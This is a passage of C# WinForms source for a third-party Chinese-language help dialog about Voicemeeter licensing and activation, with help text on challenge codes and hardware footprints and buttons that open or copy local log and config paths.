  官方优先建议恢复足迹备份，找回原挑战码以复用原有授权。

可提炼的三条经验
1. 硬件没变：先恢复足迹，不花 REGEN 次数。
2. 硬件已换（CPU / 主板）：足迹无效，只能用 REGEN 或重新购买。
3. 驱动 / 系统更新后失效：先怀疑挑战码已变，别急着重买授权。

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

免责声明
以上内容由「杨爽工作室」整理自 VB-Audio 官方公开说明与实际沟通记录，仅供查阅参考；
授权规则、价格、次数以 VB-Audio 官方页面为准。
本启动器为第三方汉化工具，与 VB-Audio 无隶属关系。";

        static readonly Color LBg = Color.FromArgb(13, 19, 28);
        static readonly Color LPanel = Color.FromArgb(19, 27, 38);
        static readonly Color LEdit = Color.FromArgb(24, 33, 45);
        static readonly Color LFg = Color.FromArgb(226, 234, 243);
        static readonly Color LFgDim = Color.FromArgb(148, 170, 192);
        static readonly Color LAccent = Color.FromArgb(47, 129, 247);

        RichTextBox rtb;
        Button[] nav;

        static readonly string[] NavTitles = {
            "① 授权机制",
            "② 挑战码变更原因",
            "③ 变更后怎么办",
            "④ REGEN 权益",
            "⑤ 异常排查与支持",
            "⑥ 历史结论与免责"
        };

        static readonly string[] Bodies = { T1, T2, T3, T4, T5, T6 };

        public static void ShowLicense()
        {
            try
            {
                using (LicenseForm f = new LicenseForm()) f.ShowDialog();
            }
            catch { }
        }

        static Font LF(float sz, FontStyle st)
        {
            try { return new Font("Microsoft YaHei UI", sz, st); }
            catch { return new Font(FontFamily.GenericSansSerif, sz, st); }
        }

        public LicenseForm()
        {
            Text = "Voicemeeter 授权与激活帮助";
            ClientSize = new Size(820, 660);
            MinimumSize = new Size(760, 560);
            StartPosition = FormStartPosition.CenterScreen;
            BackColor = LBg;
            ForeColor = LFg;
            Font = LF(10f, FontStyle.Regular);
            MaximizeBox = false;
            AutoScaleMode = AutoScaleMode.None;
            KeyPreview = true;
            KeyDown += delegate(object s, KeyEventArgs ke) { if (ke.KeyCode == Keys.Escape) Close(); };

            Panel body = new Panel();
            body.Dock = DockStyle.Fill;
            body.BackColor = LBg;
            body.Padding = new Padding(14, 12, 14, 10);
            Controls.Add(body);

            Panel head = new Panel();
            head.Dock = DockStyle.Top;
            head.Height = 74;
            head.BackColor = LPanel;
            Controls.Add(head);

            Label t = new Label();
            t.Text = "Voicemeeter 授权与激活帮助";
            t.Font = LF(15f, FontStyle.Bold);
            t.ForeColor = LFg;
            t.AutoSize = true;
            t.Left = 20;
            t.Top = 12;
            head.Controls.Add(t);

            Label st = new Label();
            st.Text = "挑战码 / 响应码  ·  硬件足迹备份与恢复  ·  REGEN 规则  ·  官方支持渠道";
            st.Font = LF(9f, FontStyle.Regular);
            st.ForeColor = LFgDim;
            st.AutoSize = true;
            st.Left = 22;
            st.Top = 44;
            head.Controls.Add(st);

            Panel navp = new Panel();
            navp.Dock = DockStyle.Left;
            navp.Width = 196;
            navp.BackColor = LPanel;
            Controls.Add(navp);

            nav = new Button[NavTitles.Length];
            for (int i = 0; i < NavTitles.Length; i++)
            {
                Button b = new Button();
                b.Text = NavTitles[i];
                b.TextAlign = ContentAlignment.MiddleLeft;
                b.Padding = new Padding(14, 0, 0, 0);
                b.FlatStyle = FlatStyle.Flat;
                b.FlatAppearance.BorderSize = 0;
                b.SetBounds(10, 12 + i * 46, 176, 38);
                b.BackColor = LPanel;
                b.ForeColor = LFgDim;
                b.Font = LF(9.5f, FontStyle.Regular);
                b.Cursor = Cursors.Hand;
                int idx = i;
                b.Click += delegate { Select(idx); };
                navp.Controls.Add(b);
                nav[i] = b;
            }

            Panel foot = new Panel();
            foot.Dock = DockStyle.Bottom;
            foot.Height = 58;
            foot.BackColor = LPanel;
            Controls.Add(foot);

            rtb = new RichTextBox();
            rtb.Dock = DockStyle.Fill;
            rtb.BackColor = LEdit;
            rtb.ForeColor = LFg;
            rtb.BorderStyle = BorderStyle.None;
            rtb.ReadOnly = true;
            rtb.Font = LF(10.5f, FontStyle.Regular);
            rtb.ScrollBars = RichTextBoxScrollBars.Vertical;
            rtb.DetectUrls = false;
            rtb.WordWrap = true;
            body.Controls.Add(rtb);

            Button bSet = MkBtn("设置", 20, 12, 74);
            bSet.Click += delegate { SettingsForm.ShowSettings(); };
            foot.Controls.Add(bSet);

            Button bOpen = MkBtn("打开激活日志目录", 102, 12, 148);
            bOpen.Click += OpenLogDir;
            foot.Controls.Add(bOpen);

            Button bCopy = MkBtn("复制日志路径", 258, 12, 112);
            bCopy.Click += CopyLogPath;
            foot.Controls.Add(bCopy);

            Button bCfg = MkBtn("打开配置目录", 378, 12, 124);
            bCfg.Click += delegate { ConfigInfo.OpenConfigDir(); };
            foot.Controls.Add(bCfg);

            Button bClose = MkBtn("关闭", 510, 12, 80);
            bClose.Click += delegate { Close(); };
            foot.Controls.Add(bClose);

            Label tip = new Label();
            tip.Text = "第三方汉化工具，非 VB-Audio 官方产品";
            tip.AutoSize = true;
            tip.ForeColor = LFgDim;
            tip.Font = LF(8.5f, FontStyle.Regular);
            tip.Top = 22;
            foot.Controls.Add(tip);
            foot.Resize += delegate { tip.Left = foot.Width - tip.Width - 18; };

            Select(0);
        }

        Button MkBtn(string text, int x, int y, int w)
        {
            Button b = new Button();
            b.Text = text;
            b.FlatStyle = FlatStyle.Flat;
            b.FlatAppearance.BorderSize = 1;
            b.FlatAppearance.BorderColor = Color.FromArgb(58, 86, 116);
            b.BackColor = LEdit;
            b.ForeColor = LFg;
            b.Font = LF(9f, FontStyle.Regular);
            b.Cursor = Cursors.Hand;
            b.SetBounds(x, y, w, 32);
            return b;
        }

        void Select(int i)
        {
            for (int k = 0; k < nav.Length; k++)
            {
                bool on = (k == i);
                nav[k].BackColor = on ? Color.FromArgb(34, LAccent) : LPanel;
                nav[k].ForeColor = on ? Color.White : LFgDim;
                nav[k].Font = LF(9.5f, on ? FontStyle.Bold : FontStyle.Regular);
            }
            rtb.Text = Bodies[i];
            rtb.SelectionStart = 0;
            rtb.SelectionLength = 0;
            rtb.ScrollToCaret();
        }

        static string LogDir()
        {
            return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments), "Voicemeeter");
        }

        static string LogFile()
        {
            return Path.Combine(LogDir(), "Voicemeeter_ActivationLog.dat");
        }

        void OpenLogDir(object sender, EventArgs e)
        {
            try
            {
                string dir = LogDir();
                if (!Directory.Exists(dir))
                {
                    MessageBox.Show("未找到目录：\n" + dir +
                        "\n\n说明尚未产生激活日志，或本机未安装 / 未激活过 Voicemeeter。",
                        "Voicemeeter 授权与激活帮助", MessageBoxButtons.OK, MessageBoxIcon.Information);
                    return;
                }
                if (File.Exists(LogFile()))
                    Process.Start("explorer.exe", "/select,\"" + LogFile() + "\"");
                else
                    Process.Start("explorer.exe", "\"" + dir + "\"");
            }
            catch (Exception ex)
            {
                MessageBox.Show("打开目录失败：" + ex.Message,
                    "Voicemeeter 授权与激活帮助", MessageBoxButtons.OK, MessageBoxIcon.Warning);
            }
        }

        void CopyLogPath(object sender, EventArgs e)
        {
            try
            {
                Clipboard.SetText(LogFile());
                MessageBox.Show("已复制到剪贴板：\n" + LogFile(),
                    "Voicemeeter 授权与激活帮助", MessageBoxButtons.OK, MessageBoxIcon.Information);
            }
            catch (Exception ex)
            {
                MessageBox.Show("复制失败：" + ex.Message,
                    "Voicemeeter 授权与激活帮助", MessageBoxButtons.OK, MessageBoxIcon.Warning);
            }
        }
    }

}
